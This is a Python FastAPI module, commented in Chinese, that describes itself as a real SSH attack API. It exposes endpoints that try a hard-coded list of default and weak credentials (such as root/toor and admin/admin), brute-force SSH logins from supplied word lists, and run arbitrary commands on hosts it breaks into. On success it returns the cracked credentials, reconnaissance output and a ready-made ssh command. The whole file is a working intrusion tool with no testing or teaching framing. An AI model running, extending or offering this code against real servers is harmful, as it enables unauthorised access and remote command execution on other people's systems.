#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
SSH漏洞利用API - 真实SSH攻击实现
使用paramiko库进行真实的SSH连接和命令执行
"""

from fastapi import APIRouter, HTTPException
from pydantic import BaseModel
from typing import Optional, List
import paramiko
import socket

router = APIRouter(prefix="/api/ssh", tags=["ssh"])


class SSHExploitRequest(BaseModel):
    """SSH攻击请求"""
    host: str
    port: int = 22
    username: Optional[str] = None
    password: Optional[str] = None
    command: Optional[str] = None
    timeout: int = 10


class SSHBruteForceRequest(BaseModel):
    """SSH暴力破解请求"""
    host: str
    port: int = 22
    usernames: Optional[List[str]] = None
    passwords: Optional[List[str]] = None
    timeout: int = 10


@router.post("/exploit")
async def exploit_ssh(request: SSHExploitRequest):
    """
    SSH弱密码攻击 (端口22)
    使用paramiko进行真实SSH连接和命令执行
    """
    try:
        # 如果提供了凭据，直接尝试
        if request.username:
            result = try_ssh_login(
                request.host,
                request.port,
                request.username,
                request.password or '',
                request.command or 'whoami; id; uname -a',
                request.timeout
            )
            if result['success']:
                return result
        
        # 尝试常见弱密码
        weak_credentials = [
            ('root', ''),
            ('root', 'root'),
            ('root', 'toor'),
            ('root', 'password'),
            ('root', '123456'),
            ('admin', 'admin'),
            ('admin', 'password'),
            ('ubuntu', 'ubuntu'),
            ('user', 'user'),
        ]
        
        for username, password in weak_credentials:
            result = try_ssh_login(
                request.host,
                request.port,
                username,
                password,
                request.command or 'whoami; id; uname -a',
                request.timeout
            )
            if result['success']:
                return result
        
        return {
            'success': False,
            'host': request.host,
            'port': request.port,
            'message': '❌ 未找到弱密码，SSH服务可能配置了强密码',
            'recommendation': '尝试使用字典文件进行暴力破解'
        }
        
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))


@router.post("/brute-force")
async def brute_force_ssh(request: SSHBruteForceRequest):
    """
    SSH暴力破解
    """
    try:
        usernames = request.usernames or ['root', 'admin', 'user', 'ubuntu', 'centos']
        passwords = request.passwords or ['', 'admin', 'password', 'root', '123456', 'toor', '12345']
        
        for username in usernames:
            for password in passwords:
                result = try_ssh_login(
                    request.host,
                    request.port,
                    username,
                    password,
                    'whoami; id; uname -a',
                    request.timeout
                )
                if result['success']:
                    return {
                        'success': True,
                        'credentials': result['credentials'],
                        'output': result.get('output', ''),
                        'message': f"✅ 成功破解! 用户名: {username}, 密码: {password or '(空)'}"
                    }
        
        return {
            'success': False,
            'message': '❌ 暴力破解失败，未找到有效凭据'
        }
        
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))


@router.post("/execute")
async def execute_ssh_command(
    host: str,
    port: int,
    username: str,
    password: str,
    command: str,
    timeout: int = 30
):
    """
    通过SSH执行命令
    """
    try:
        result = try_ssh_login(host, port, username, password, command, timeout)
        return result
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))


def try_ssh_login(
    host: str,
    port: int,
    username: str,
    password: str,
    command: str,
    timeout: int = 10
) -> dict:
    """
    尝试SSH登录并执行命令 - 真实攻击实现
    """
    try:
        # 创建SSH客户端
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        
        # 尝试连接
        client.connect(
            host,
            port=port,
            username=username,
            password=password,
            timeout=timeout,
            allow_agent=False,
            look_for_keys=False,
            banner_timeout=timeout
        )
        
        # 执行命令
        stdin, stdout, stderr = client.exec_command(command, timeout=timeout)
        output = stdout.read().decode('utf-8', errors='ignore')
        error = stderr.read().decode('utf-8', errors='ignore')
        
        # 获取SSH服务器信息
        transport = client.get_transport()
        server_version = transport.remote_version if transport else 'Unknown'
        
        client.close()
        
        return {
            'success': True,
            'host': host,
            'port': port,
            'credentials': {
                'username': username,
                'password': password or '(空密码)',
                'note': 'SSH弱密码'
            },
            'message': f'✅ 成功使用 {username}:{password or "(空)"} 连接SSH',
            'output': output,
            'error': error if error else None,
            'command': command,
            'server_version': server_version,
            'shell_available': True,
            'shell_command': f'ssh {username}@{host} -p {port}'
        }
        
    except paramiko.AuthenticationException:
        return {
            'success': False,
            'error': 'Authentication failed - Invalid credentials'
        }
    except paramiko.SSHException as e:
        return {
            'success': False,
            'error': f'SSH error: {str(e)}'
        }
    except socket.timeout:
        return {
            'success': False,
            'error': 'Connection timeout'
        }
    except Exception as e:
        return {
            'success': False,
            'error': str(e)
        }


def register_ssh_routes(app):
    """注册SSH API路由"""
    app.include_router(router)
    print("✅ [STARTUP] SSH漏洞利用API注册成功")
